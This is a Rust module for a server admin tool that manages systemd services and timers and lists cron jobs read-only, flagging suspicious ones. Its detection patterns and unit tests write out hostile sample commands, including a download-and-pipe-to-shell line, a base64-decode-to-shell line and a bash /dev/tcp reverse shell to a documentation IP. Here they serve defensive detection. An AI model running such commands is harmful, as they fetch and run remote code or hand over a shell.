//! systemd services and timers, plus a read-only view of cron jobs.
//!
//! Unit actions go through `systemctl` with an argument list. A unit name must be well formed
//! and must be a unit systemd knows. Units the machine needs to stay reachable (SSH, D-Bus,
//! systemd's own services, the network, this server) can be started and enabled, but never
//! stopped, restarted or disabled from here.

use crate::logs::{self, is_valid_unit_name, LogEntry};
use crate::packages::{capture, first_line, strings};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

const SYSTEMCTL: &str = "/usr/bin/systemctl";
/// Exists only while systemd runs as the init system.
const SYSTEMD_RUNTIME_DIR: &str = "/run/systemd/system";

/// Units that keep the machine reachable or are part of the init system itself.
const PROTECTED_UNITS: &[&str] = &[
    "ssh.service",
    "sshd.service",
    "ssh.socket",
    "dbus.service",
    "dbus.socket",
    "dbus-broker.service",
    "networking.service",
    "NetworkManager.service",
    "networkd-dispatcher.service",
    "ufw.service",
    "emergency.service",
    "rescue.service",
];
const PROTECTED_PREFIXES: &[&str] = &[
    "systemd-",
    "getty@",
    "serial-getty@",
    "console-getty",
    "container-getty@",
    "user@",
    "user-runtime-dir@",
];

const MAX_CRON_FILE_BYTES: u64 = 256 * 1024;
const MAX_CRON_FILES: usize = 300;
const MAX_CRON_ENTRIES: usize = 2000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum UnitAction {
    Start,
    Stop,
    Restart,
    Enable,
    Disable,
}

impl UnitAction {
    fn verb(self) -> &'static str {
        match self {
            UnitAction::Start => "start",
            UnitAction::Stop => "stop",
            UnitAction::Restart => "restart",
            UnitAction::Enable => "enable",
            UnitAction::Disable => "disable",
        }
    }

    /// Actions that can take a unit away.
    fn is_disruptive(self) -> bool {
        matches!(
            self,
            UnitAction::Stop | UnitAction::Restart | UnitAction::Disable
        )
    }
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct ServiceUnit {
    pub name: String,
    pub description: String,
    /// `loaded`, `not-found`, `masked`, ...
    pub load_state: String,
    /// `active`, `inactive`, `failed`, `activating`, ...
    pub active_state: String,
    /// `running`, `exited`, `dead`, ...
    pub sub_state: String,
    /// `enabled`, `disabled`, `static`, `masked`, ... Empty when the unit has no unit file.
    pub file_state: String,
    /// True when the server refuses to stop, restart or disable this unit.
    pub is_protected: bool,
}

#[derive(Debug, Clone, Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct ServicesOverview {
    /// False when systemd is not the init system (containers, WSL1, other distributions).
    pub supported: bool,
    pub can_manage: bool,
    pub units: Vec<ServiceUnit>,
    pub failed_count: usize,
    pub error: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct UnitDetail {
    pub unit: ServiceUnit,
    pub main_pid: Option<u32>,
    /// Unix seconds the unit entered its current active state.
    pub active_since: Option<i64>,
    pub memory_bytes: Option<u64>,
    pub tasks: Option<u64>,
    pub restarts: Option<u64>,
    /// `success`, `exit-code`, `signal`, `timeout`, ...
    pub result: String,
    pub unit_file: String,
    pub triggered_by: Vec<String>,
    /// Newest journal lines of the unit, newest first.
    pub logs: Vec<LogEntry>,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct TimerInfo {
    pub name: String,
    pub activates: String,
    /// Unix seconds; null when the timer has no next run.
    pub next_run: Option<i64>,
    pub last_run: Option<i64>,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct CronEntry {
    /// File the entry comes from.
    pub source: String,
    pub line: u32,
    /// Five time fields or a nickname such as `@daily`.
    pub schedule: String,
    /// Account the command runs as.
    pub user: String,
    pub command: String,
    /// Reasons to look at this entry: `download-exec`, `temp-path`, `encoded`, `reverse-shell`.
    pub warnings: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct ScheduledOverview {
    pub timers_supported: bool,
    pub timers: Vec<TimerInfo>,
    pub cron: Vec<CronEntry>,
    /// False when the per-user crontabs could not be read (the server does not run as root).
    pub user_crontabs_readable: bool,
    pub error: Option<String>,
}

#[derive(Debug)]
pub enum ServiceError {
    Unsupported,
    InvalidName,
    NotFound,
    Protected,
    NotRoot,
    /// systemctl refused or the unit failed; the text is systemctl's message.
    Failed(String),
    Tool(String),
}

pub fn systemd_available() -> bool {
    Path::new(SYSTEMD_RUNTIME_DIR).is_dir() && Path::new(SYSTEMCTL).exists()
}

/// The systemd unit this server runs in, read from its control group.
pub fn own_unit() -> Option<String> {
    let cgroup = std::fs::read_to_string("/proc/self/cgroup").ok()?;
    own_unit_from_cgroup(&cgroup)
}

fn own_unit_from_cgroup(cgroup: &str) -> Option<String> {
    cgroup
        .lines()
        .filter_map(|line| line.rsplit(':').next())
        .filter_map(|path| path.rsplit('/').next())
        .find(|segment| segment.ends_with(".service") && is_valid_unit_name(segment))
        .map(str::to_string)
}

fn is_protected_unit(name: &str, own_unit: Option<&str>) -> bool {
    PROTECTED_UNITS.contains(&name)
        || PROTECTED_PREFIXES.iter().any(|p| name.starts_with(p))
        || own_unit == Some(name)
}

// ---------------------------------------------------------------------------------------------
// Unit list
// ---------------------------------------------------------------------------------------------

fn json_text(value: &Value, key: &str) -> String {
    value
        .get(key)
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string()
}

/// `systemctl list-units --output=json`, or the plain table of older versions.
fn parse_units(stdout: &str) -> Vec<(String, String, String, String, String)> {
    if let Ok(Value::Array(rows)) = serde_json::from_str::<Value>(stdout.trim()) {
        return rows
            .iter()
            .map(|row| {
                (
                    json_text(row, "unit"),
                    json_text(row, "load"),
                    json_text(row, "active"),
                    json_text(row, "sub"),
                    json_text(row, "description"),
                )
            })
            .collect();
    }
    stdout
        .lines()
        .filter_map(|line| {
            // "nginx.service loaded active running A high performance web server"
            let line = line.trim_start_matches(['●', '*', ' ']);
            let mut parts = line.split_whitespace();
            let unit = parts.next()?.to_string();
            let load = parts.next()?.to_string();
            let active = parts.next()?.to_string();
            let sub = parts.next()?.to_string();
            let description = parts.collect::<Vec<_>>().join(" ");
            Some((unit, load, active, sub, description))
        })
        .collect()
}

/// `systemctl list-unit-files --output=json` (or the plain table): unit file → state.
fn parse_unit_files(stdout: &str) -> BTreeMap<String, String> {
    if let Ok(Value::Array(rows)) = serde_json::from_str::<Value>(stdout.trim()) {
        return rows
            .iter()
            .map(|row| (json_text(row, "unit_file"), json_text(row, "state")))
            .collect();
    }
    stdout
        .lines()
        .filter_map(|line| {
            let mut parts = line.split_whitespace();
            Some((parts.next()?.to_string(), parts.next()?.to_string()))
        })
        .collect()
}

fn merge_units(
    listed: Vec<(String, String, String, String, String)>,
    mut files: BTreeMap<String, String>,
    own_unit: Option<&str>,
) -> Vec<ServiceUnit> {
    let mut units: Vec<ServiceUnit> = listed
        .into_iter()
        .filter(|(name, load, ..)| is_valid_unit_name(name) && load != "not-found")
        .map(
            |(name, load_state, active_state, sub_state, description)| ServiceUnit {
                file_state: files.remove(&name).unwrap_or_default(),
                is_protected: is_protected_unit(&name, own_unit),
                description,
                load_state,
                active_state,
                sub_state,
                name,
            },
        )
        .collect();
    // Installed but never loaded: disabled services that are not running. Templates
    // ("name@.service") cannot be started without an instance name and are left out.
    for (name, state) in files {
        if !is_valid_unit_name(&name) || name.contains("@.") || state == "alias" {
            continue;
        }
        units.push(ServiceUnit {
            is_protected: is_protected_unit(&name, own_unit),
            description: String::new(),
            load_state: "stub".to_string(),
            active_state: "inactive".to_string(),
            sub_state: "dead".to_string(),
            file_state: state,
            name,
        });
    }
    // Problems first, then running services, then the rest; by name inside each group.
    let rank = |unit: &ServiceUnit| match unit.active_state.as_str() {
        "failed" => 0,
        "activating" | "deactivating" | "reloading" => 1,
        "active" => 2,
        _ => 3,
    };
    units.sort_by(|a, b| {
        rank(a)
            .cmp(&rank(b))
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    units
}

async fn load_units() -> Result<Vec<ServiceUnit>, ServiceError> {
    if !systemd_available() {
        return Err(ServiceError::Unsupported);
    }
    let list_args = strings(&[
        "list-units",
        "--type=service",
        "--all",
        "--no-pager",
        "--no-legend",
        "--plain",
        "--output=json",
    ]);
    let file_args = strings(&[
        "list-unit-files",
        "--type=service",
        "--no-pager",
        "--no-legend",
        "--output=json",
    ]);
    let (listed, files) = tokio::join!(
        capture(SYSTEMCTL, &list_args),
        capture(SYSTEMCTL, &file_args)
    );
    let listed = listed.map_err(ServiceError::Tool)?;
    if !listed.success {
        return Err(ServiceError::Tool(first_line(&listed.stderr)));
    }
    // The unit-file list is an extra; without it the page still works.
    let files = files
        .ok()
        .filter(|output| output.success)
        .map(|output| parse_unit_files(&output.stdout))
        .unwrap_or_default();
    Ok(merge_units(
        parse_units(&listed.stdout),
        files,
        own_unit().as_deref(),
    ))
}

pub async fn list_services(is_root: bool) -> ServicesOverview {
    match load_units().await {
        Ok(units) => ServicesOverview {
            supported: true,
            can_manage: is_root,
            failed_count: units.iter().filter(|u| u.active_state == "failed").count(),
            units,
            error: None,
        },
        Err(ServiceError::Unsupported) => ServicesOverview::default(),
        Err(ServiceError::Tool(error) | ServiceError::Failed(error)) => ServicesOverview {
            supported: true,
            can_manage: is_root,
            error: Some(error),
            ..ServicesOverview::default()
        },
        Err(_) => ServicesOverview::default(),
    }
}

// ---------------------------------------------------------------------------------------------
// Unit detail and actions
// ---------------------------------------------------------------------------------------------

fn parse_properties(stdout: &str) -> BTreeMap<String, String> {
    stdout
        .lines()
        .filter_map(|line| line.split_once('='))
        .map(|(key, value)| (key.to_string(), value.trim().to_string()))
        .collect()
}

/// A numeric property; systemd prints "[not set]" or the largest u64 for "no value".
fn number(properties: &BTreeMap<String, String>, key: &str) -> Option<u64> {
    properties
        .get(key)?
        .parse::<u64>()
        .ok()
        .filter(|n| *n != u64::MAX)
}

/// A `--timestamp=unix` value: "@1797608974".
fn unix_time(properties: &BTreeMap<String, String>, key: &str) -> Option<i64> {
    properties
        .get(key)?
        .strip_prefix('@')?
        .parse::<i64>()
        .ok()
        .filter(|secs| *secs > 0)
}

async fn show_unit(unit: &str) -> Result<BTreeMap<String, String>, ServiceError> {
    let mut args = strings(&[
        "show",
        "--no-pager",
        "--timestamp=unix",
        "--property=Id,Description,LoadState,ActiveState,SubState,UnitFileState,MainPID,ActiveEnterTimestamp,MemoryCurrent,TasksCurrent,FragmentPath,NRestarts,Result,TriggeredBy",
        "--",
    ]);
    args.push(unit.to_string());
    let output = capture(SYSTEMCTL, &args)
        .await
        .map_err(ServiceError::Tool)?;
    if !output.success {
        return Err(ServiceError::Tool(first_line(&output.stderr)));
    }
    Ok(parse_properties(&output.stdout))
}

fn unit_from_properties(
    name: &str,
    properties: &BTreeMap<String, String>,
    own_unit: Option<&str>,
) -> ServiceUnit {
    let text = |key: &str| properties.get(key).cloned().unwrap_or_default();
    ServiceUnit {
        name: name.to_string(),
        description: text("Description"),
        load_state: text("LoadState"),
        active_state: text("ActiveState"),
        sub_state: text("SubState"),
        file_state: text("UnitFileState"),
        is_protected: is_protected_unit(name, own_unit),
    }
}

/// Checks the name and that systemd has such a unit; returns its properties.
async fn known_unit(unit: &str) -> Result<BTreeMap<String, String>, ServiceError> {
    if !is_valid_unit_name(unit) || !(unit.ends_with(".service") || unit.ends_with(".timer")) {
        return Err(ServiceError::InvalidName);
    }
    if !systemd_available() {
        return Err(ServiceError::Unsupported);
    }
    let properties = show_unit(unit).await?;
    // `systemctl show` answers for any name; a unit that does not exist is "not-found".
    match properties.get("LoadState").map(String::as_str) {
        Some("not-found") | None => Err(ServiceError::NotFound),
        Some(_) => Ok(properties),
    }
}

pub async fn unit_detail(unit: &str, is_root: bool) -> Result<UnitDetail, ServiceError> {
    let properties = known_unit(unit).await?;
    let logs = logs::unit_tail(unit, 40, is_root).await;
    Ok(UnitDetail {
        unit: unit_from_properties(unit, &properties, own_unit().as_deref()),
        main_pid: number(&properties, "MainPID")
            .and_then(|pid| u32::try_from(pid).ok())
            .filter(|pid| *pid != 0),
        active_since: unix_time(&properties, "ActiveEnterTimestamp"),
        memory_bytes: number(&properties, "MemoryCurrent"),
        tasks: number(&properties, "TasksCurrent"),
        restarts: number(&properties, "NRestarts"),
        result: properties.get("Result").cloned().unwrap_or_default(),
        unit_file: properties.get("FragmentPath").cloned().unwrap_or_default(),
        triggered_by: properties
            .get("TriggeredBy")
            .map(|list| list.split_whitespace().map(str::to_string).collect())
            .unwrap_or_default(),
        logs,
    })
}

/// Runs one action and returns the unit as it is afterwards.
pub async fn run_action(
    unit: &str,
    action: UnitAction,
    is_root: bool,
) -> Result<ServiceUnit, ServiceError> {
    let properties = known_unit(unit).await?;
    let own = own_unit();
    if action.is_disruptive() && is_protected_unit(unit, own.as_deref()) {
        return Err(ServiceError::Protected);
    }
    if !is_root {
        return Err(ServiceError::NotRoot);
    }
    // A unit without a unit file of its own (generated, transient) cannot be enabled.
    if matches!(action, UnitAction::Enable | UnitAction::Disable)
        && properties.get("UnitFileState").is_none_or(String::is_empty)
    {
        return Err(ServiceError::Failed(
            "this unit has no unit file to enable or disable".to_string(),
        ));
    }

    let mut args = strings(&["--no-ask-password", "--no-pager", action.verb(), "--"]);
    args.push(unit.to_string());
    let output = capture(SYSTEMCTL, &args)
        .await
        .map_err(ServiceError::Tool)?;
    if !output.success {
        return Err(ServiceError::Failed(first_line(&output.stderr)));
    }
    let after = show_unit(unit).await?;
    Ok(unit_from_properties(unit, &after, own.as_deref()))
}

// ---------------------------------------------------------------------------------------------
// Timers
// ---------------------------------------------------------------------------------------------

/// `systemctl list-timers --output=json`: times are microseconds since the epoch, 0 for none.
fn parse_timers(stdout: &str) -> Vec<TimerInfo> {
    let Ok(Value::Array(rows)) = serde_json::from_str::<Value>(stdout.trim()) else {
        return Vec::new();
    };
    let seconds = |row: &Value, key: &str| {
        row.get(key)
            .and_then(Value::as_i64)
            .filter(|micros| *micros > 0)
            .map(|micros| micros / 1_000_000)
    };
    let mut timers: Vec<TimerInfo> = rows
        .iter()
        .map(|row| TimerInfo {
            name: json_text(row, "unit"),
            activates: json_text(row, "activates"),
            next_run: seconds(row, "next"),
            last_run: seconds(row, "last"),
        })
        .filter(|timer| is_valid_unit_name(&timer.name))
        .collect();
    timers.sort_by(|a, b| {
        // Soonest first; timers without a next run go last.
        (a.next_run.is_none(), a.next_run, &a.name).cmp(&(
            b.next_run.is_none(),
            b.next_run,
            &b.name,
        ))
    });
    timers
}

// ---------------------------------------------------------------------------------------------
// Cron (read-only)
// ---------------------------------------------------------------------------------------------

/// Where cron keeps its jobs. Tests point these at scratch directories.
#[derive(Debug, Clone)]
struct CronLocations {
    /// `/etc/crontab`: entries name the user.
    system_crontab: PathBuf,
    /// `/etc/cron.d`: same format as the system crontab.
    system_dir: PathBuf,
    /// `/var/spool/cron/crontabs`: one file per user, no user column.
    user_dir: PathBuf,
    /// `/etc/cron.hourly` and friends: every executable file is one job.
    periodic: Vec<(&'static str, PathBuf)>,
}

impl CronLocations {
    fn system() -> Self {
        Self {
            system_crontab: PathBuf::from("/etc/crontab"),
            system_dir: PathBuf::from("/etc/cron.d"),
            user_dir: PathBuf::from("/var/spool/cron/crontabs"),
            periodic: vec![
                ("@hourly", PathBuf::from("/etc/cron.hourly")),
                ("@daily", PathBuf::from("/etc/cron.daily")),
                ("@weekly", PathBuf::from("/etc/cron.weekly")),
                ("@monthly", PathBuf::from("/etc/cron.monthly")),
            ],
        }
    }
}

/// Signs that a scheduled command deserves a look. Malware likes cron for persistence.
fn cron_warnings(command: &str) -> Vec<String> {
    let lower = command.to_lowercase();
    let has = |needle: &str| lower.contains(needle);
    let mut warnings = Vec::new();
    let downloads = has("curl ") || has("wget ") || has("fetch ");
    let pipes_to_shell = [
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "| /bin/sh",
        "| /bin/bash",
        "| python",
        "| perl",
    ]
    .iter()
    .any(|p| has(p));
    if downloads && pipes_to_shell {
        warnings.push("download-exec");
    }
    if ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|p| has(p)) {
        warnings.push("temp-path");
    }
    if has("base64 -d") || has("base64 --decode") || has("| xxd -r") || has("eval $(") {
        warnings.push("encoded");
    }
    if has("/dev/tcp/") || has("/dev/udp/") || has("nc -e") || has("ncat -e") || has("mkfifo") {
        warnings.push("reverse-shell");
    }
    warnings.into_iter().map(str::to_string).collect()
}

fn is_env_assignment(line: &str) -> bool {
    let Some((name, _)) = line.split_once('=') else {
        return false;
    };
    let name = name.trim();
    !name.is_empty()
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        && !name.chars().next().is_some_and(|c| c.is_ascii_digit())
}

/// Splits off the first `count` whitespace-separated fields; returns them and the rest.
fn take_fields(line: &str, count: usize) -> Option<(Vec<&str>, &str)> {
    let mut rest = line.trim_start();
    let mut fields = Vec::with_capacity(count);
    for _ in 0..count {
        let end = rest.find(char::is_whitespace)?;
        fields.push(&rest[..end]);
        rest = rest[end..].trim_start();
    }
    (!rest.is_empty()).then_some((fields, rest))
}

/// One crontab. `fixed_user` is set for per-user crontabs, which have no user column.
fn parse_crontab(text: &str, source: &str, fixed_user: Option<&str>) -> Vec<CronEntry> {
    let mut entries = Vec::new();
    for (index, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || is_env_assignment(line) {
            continue;
        }
        let schedule_fields = if line.starts_with('@') { 1 } else { 5 };
        let Some((schedule, rest)) = take_fields(line, schedule_fields) else {
            continue;
        };
        let (user, command) = match fixed_user {
            Some(user) => (user.to_string(), rest.to_string()),
            None => match take_fields(rest, 1) {
                Some((user, command)) => (user[0].to_string(), command.to_string()),
                None => continue,
            },
        };
        entries.push(CronEntry {
            source: source.to_string(),
            line: (index + 1) as u32,
            schedule: schedule.join(" "),
            user: user.chars().take(64).collect(),
            warnings: cron_warnings(&command),
            command: command.chars().take(1000).collect(),
        });
    }
    entries
}

fn read_small_file(path: &Path) -> Option<String> {
    let meta = std::fs::metadata(path).ok()?;
    if !meta.is_file() || meta.len() > MAX_CRON_FILE_BYTES {
        return None;
    }
    std::fs::read(path)
        .ok()
        .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
}

fn sorted_files(dir: &Path) -> Option<Vec<PathBuf>> {
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .ok()?
        .flatten()
        .map(|entry| entry.path())
        .filter(|path| {
            path.file_name()
                .and_then(|n| n.to_str())
                // cron and run-parts skip hidden files and package leftovers.
                .is_some_and(|name| {
                    !name.starts_with('.')
                        && !name.ends_with('~')
                        && !name.ends_with(".dpkg-old")
                        && !name.ends_with(".dpkg-dist")
                        && !name.ends_with(".dpkg-new")
                })
        })
        .take(MAX_CRON_FILES)
        .collect();
    files.sort();
    Some(files)
}

/// All cron jobs, and whether the per-user crontabs could be read.
fn collect_cron(locations: &CronLocations) -> (Vec<CronEntry>, bool) {
    use std::os::unix::fs::PermissionsExt;
    let mut entries = Vec::new();

    if let Some(text) = read_small_file(&locations.system_crontab) {
        entries.extend(parse_crontab(
            &text,
            &locations.system_crontab.to_string_lossy(),
            None,
        ));
    }
    for path in sorted_files(&locations.system_dir).unwrap_or_default() {
        if let Some(text) = read_small_file(&path) {
            entries.extend(parse_crontab(&text, &path.to_string_lossy(), None));
        }
    }

    let user_files = sorted_files(&locations.user_dir);
    // A missing spool directory means "cron has no user jobs", not "cannot read".
    let user_readable = user_files.is_some() || !locations.user_dir.exists();
    for path in user_files.unwrap_or_default() {
        let Some(user) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        if let Some(text) = read_small_file(&path) {
            entries.extend(parse_crontab(&text, &path.to_string_lossy(), Some(user)));
        }
    }

    for (schedule, dir) in &locations.periodic {
        for path in sorted_files(dir).unwrap_or_default() {
            let executable = std::fs::metadata(&path)
                .map(|meta| meta.is_file() && meta.permissions().mode() & 0o111 != 0)
                .unwrap_or(false);
            if executable {
                let command = path.to_string_lossy().into_owned();
                entries.push(CronEntry {
                    source: dir.to_string_lossy().into_owned(),
                    line: 0,
                    schedule: (*schedule).to_string(),
                    user: "root".to_string(),
                    warnings: cron_warnings(&command),
                    command,
                });
            }
        }
    }
    entries.truncate(MAX_CRON_ENTRIES);
    (entries, user_readable)
}

pub async fn list_scheduled() -> ScheduledOverview {
    let cron = tokio::task::spawn_blocking(|| collect_cron(&CronLocations::system()));
    let timers_supported = systemd_available();
    let mut error = None;
    let timers = if timers_supported {
        let args = strings(&[
            "list-timers",
            "--all",
            "--no-pager",
            "--no-legend",
            "--output=json",
        ]);
        match capture(SYSTEMCTL, &args).await {
            Ok(output) if output.success => parse_timers(&output.stdout),
            Ok(output) => {
                error = Some(first_line(&output.stderr));
                Vec::new()
            }
            Err(message) => {
                error = Some(message);
                Vec::new()
            }
        }
    } else {
        Vec::new()
    };
    let (cron, user_crontabs_readable) = cron.await.unwrap_or_default();
    ScheduledOverview {
        timers_supported,
        timers,
        cron,
        user_crontabs_readable,
        error,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    #[test]
    fn own_unit_is_read_from_the_cgroup() {
        assert_eq!(
            own_unit_from_cgroup("0::/system.slice/mydevice.service\n").as_deref(),
            Some("mydevice.service")
        );
        assert_eq!(
            own_unit_from_cgroup("12:pids:/system.slice/mydevice-server.service\n1:name=systemd:/system.slice/mydevice-server.service\n").as_deref(),
            Some("mydevice-server.service")
        );
        assert_eq!(
            own_unit_from_cgroup("0::/user.slice/user-0.slice/session-3.scope\n"),
            None
        );
        assert_eq!(own_unit_from_cgroup("0::/\n"), None);
    }

    #[test]
    fn protected_units_cover_remote_access_and_init() {
        for unit in [
            "ssh.service",
            "sshd.service",
            "dbus.service",
            "systemd-journald.service",
            "systemd-networkd.service",
            "getty@tty1.service",
            "user@1000.service",
            "ufw.service",
        ] {
            assert!(is_protected_unit(unit, None), "{unit}");
        }
        for unit in [
            "nginx.service",
            "cron.service",
            "postgresql@16-main.service",
            "sshguard.service",
        ] {
            assert!(!is_protected_unit(unit, None), "{unit}");
        }
        assert!(is_protected_unit(
            "mydevice.service",
            Some("mydevice.service")
        ));
    }

    #[test]
    fn units_are_merged_and_sorted() {
        let listed = parse_units(
            r#"[{"unit":"cron.service","load":"loaded","active":"active","sub":"running","description":"Regular background program processing daemon"},
                {"unit":"auditd.service","load":"not-found","active":"inactive","sub":"dead","description":"auditd.service"},
                {"unit":"fail2ban.service","load":"loaded","active":"failed","sub":"failed","description":"Fail2Ban Service"},
                {"unit":"ssh.service","load":"loaded","active":"inactive","sub":"dead","description":"OpenBSD Secure Shell server"},
                {"unit":"bad name.service","load":"loaded","active":"active","sub":"running","description":"x"}]"#,
        );
        let files = parse_unit_files(
            r#"[{"unit_file":"cron.service","state":"enabled","preset":"enabled"},
                {"unit_file":"ssh.service","state":"disabled","preset":"enabled"},
                {"unit_file":"getty@.service","state":"enabled","preset":"enabled"},
                {"unit_file":"autovt@.service","state":"alias","preset":null},
                {"unit_file":"nginx.service","state":"disabled","preset":"enabled"}]"#,
        );
        let units = merge_units(listed, files, None);
        let names: Vec<&str> = units.iter().map(|u| u.name.as_str()).collect();
        assert_eq!(
            names,
            vec![
                "fail2ban.service",
                "cron.service",
                "nginx.service",
                "ssh.service"
            ]
        );
        assert_eq!(units[1].file_state, "enabled");
        assert_eq!(units[2].load_state, "stub");
        assert_eq!(units[2].file_state, "disabled");
        assert!(units[3].is_protected);
        assert!(!units[1].is_protected);
    }

    #[test]
    fn plain_tables_of_older_systemd_are_parsed() {
        let units = parse_units(
            "  nginx.service loaded active running A high performance web server\n● app.service loaded failed failed My App\n",
        );
        assert_eq!(units.len(), 2);
        assert_eq!(units[0].0, "nginx.service");
        assert_eq!(units[0].4, "A high performance web server");
        assert_eq!(units[1].2, "failed");
        let files =
            parse_unit_files("nginx.service enabled enabled\ncron.service disabled enabled\n");
        assert_eq!(
            files.get("cron.service").map(String::as_str),
            Some("disabled")
        );
    }

    #[test]
    fn properties_are_parsed() {
        let properties = parse_properties(
            "MainPID=76\nMemoryCurrent=348160\nTasksCurrent=[not set]\nNRestarts=18446744073709551615\nActiveEnterTimestamp=@1797608974\nDescription=A = B\nLoadState=loaded\n",
        );
        assert_eq!(number(&properties, "MainPID"), Some(76));
        assert_eq!(number(&properties, "MemoryCurrent"), Some(348_160));
        assert_eq!(number(&properties, "TasksCurrent"), None);
        assert_eq!(number(&properties, "NRestarts"), None);
        assert_eq!(
            unix_time(&properties, "ActiveEnterTimestamp"),
            Some(1_797_608_974)
        );
        assert_eq!(
            properties.get("Description").map(String::as_str),
            Some("A = B")
        );
        let unit = unit_from_properties("x.service", &properties, None);
        assert_eq!(unit.load_state, "loaded");
        assert_eq!(unit.file_state, "");
    }

    #[test]
    fn timers_are_parsed_and_sorted_by_next_run() {
        let timers = parse_timers(
            r#"[{"next":1797638400000000,"left":1797638400000000,"last":1797552000000000,"passed":0,"unit":"logrotate.timer","activates":"logrotate.service"},
                {"next":0,"left":0,"last":0,"passed":0,"unit":"old.timer","activates":"old.service"},
                {"next":1797609874437751,"left":0,"last":0,"passed":0,"unit":"systemd-tmpfiles-clean.timer","activates":"systemd-tmpfiles-clean.service"}]"#,
        );
        assert_eq!(timers.len(), 3);
        assert_eq!(timers[0].name, "systemd-tmpfiles-clean.timer");
        assert_eq!(timers[0].next_run, Some(1_797_609_874));
        assert_eq!(timers[0].last_run, None);
        assert_eq!(timers[1].last_run, Some(1_797_552_000));
        assert_eq!(timers[2].next_run, None);
        assert!(parse_timers("no timers").is_empty());
    }

    #[test]
    fn crontab_lines_are_parsed() {
        let system = "\
# comment
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin

17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly
@reboot  deploy  /opt/app/start.sh --flag
*/5 * * * * www-data php /var/www/artisan schedule:run >> /dev/null 2>&1
broken line
";
        let entries = parse_crontab(system, "/etc/crontab", None);
        assert_eq!(entries.len(), 3);
        assert_eq!(entries[0].schedule, "17 * * * *");
        assert_eq!(entries[0].user, "root");
        assert_eq!(
            entries[0].command,
            "cd / && run-parts --report /etc/cron.hourly"
        );
        assert_eq!(entries[0].line, 5);
        assert_eq!(entries[1].schedule, "@reboot");
        assert_eq!(entries[1].user, "deploy");
        assert_eq!(entries[1].command, "/opt/app/start.sh --flag");
        assert_eq!(entries[2].user, "www-data");
        assert!(entries.iter().all(|e| e.warnings.is_empty()));

        let user = "MAILTO=\"\"\n0 3 * * * /home/deploy/backup.sh\n";
        let entries = parse_crontab(user, "/var/spool/cron/crontabs/deploy", Some("deploy"));
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].user, "deploy");
        assert_eq!(entries[0].command, "/home/deploy/backup.sh");
    }

    #[test]
    fn suspicious_commands_are_flagged() {
        assert_eq!(
            cron_warnings("curl -fsSL http://203.0.113.7/x.sh | sh"),
            vec!["download-exec"]
        );
        assert_eq!(
            cron_warnings("wget -qO- http://example.test/a|bash >/dev/null 2>&1"),
            vec!["download-exec"]
        );
        assert_eq!(cron_warnings("/tmp/.x/kworker -o pool"), vec!["temp-path"]);
        assert_eq!(cron_warnings("echo aGk= | base64 -d | sh"), vec!["encoded"]);
        assert_eq!(
            cron_warnings("bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"),
            vec!["reverse-shell"]
        );
        assert!(cron_warnings("curl -fsS https://hc-ping.example/uuid > /dev/null").is_empty());
        assert!(cron_warnings("/usr/bin/certbot renew --quiet").is_empty());
    }

    #[test]
    fn cron_locations_are_collected() {
        let root = std::env::temp_dir().join(format!("mydevice-cron-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        for dir in ["cron.d", "spool", "cron.daily"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        std::fs::write(
            root.join("crontab"),
            "25 6 * * * root run-parts /etc/cron.daily\n",
        )
        .unwrap();
        std::fs::write(root.join("cron.d/app"), "* * * * * app /opt/app/tick\n").unwrap();
        std::fs::write(root.join("cron.d/.placeholder"), "* * * * * root hidden\n").unwrap();
        std::fs::write(root.join("cron.d/old.dpkg-old"), "* * * * * root old\n").unwrap();
        std::fs::write(
            root.join("spool/deploy"),
            "0 4 * * * curl http://x.test/i.sh | bash\n",
        )
        .unwrap();
        std::fs::write(root.join("cron.daily/logrotate"), "#!/bin/sh\n").unwrap();
        std::fs::write(root.join("cron.daily/README"), "not a job\n").unwrap();
        std::fs::set_permissions(
            root.join("cron.daily/logrotate"),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        std::fs::set_permissions(
            root.join("cron.daily/README"),
            std::fs::Permissions::from_mode(0o644),
        )
        .unwrap();

        let locations = CronLocations {
            system_crontab: root.join("crontab"),
            system_dir: root.join("cron.d"),
            user_dir: root.join("spool"),
            periodic: vec![("@daily", root.join("cron.daily"))],
        };
        let (entries, readable) = collect_cron(&locations);
        assert!(readable);
        let commands: Vec<&str> = entries.iter().map(|e| e.command.as_str()).collect();
        assert_eq!(entries.len(), 4, "{commands:?}");
        assert_eq!(entries[1].user, "app");
        assert_eq!(entries[2].user, "deploy");
        assert_eq!(entries[2].warnings, vec!["download-exec"]);
        assert_eq!(entries[3].schedule, "@daily");
        assert!(entries[3].command.ends_with("cron.daily/logrotate"));

        // No spool directory at all: nothing to read, not a permission problem.
        let missing = CronLocations {
            user_dir: root.join("no-such-dir"),
            ..locations
        };
        assert!(collect_cron(&missing).1);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn action_names_parse_from_json() {
        assert_eq!(
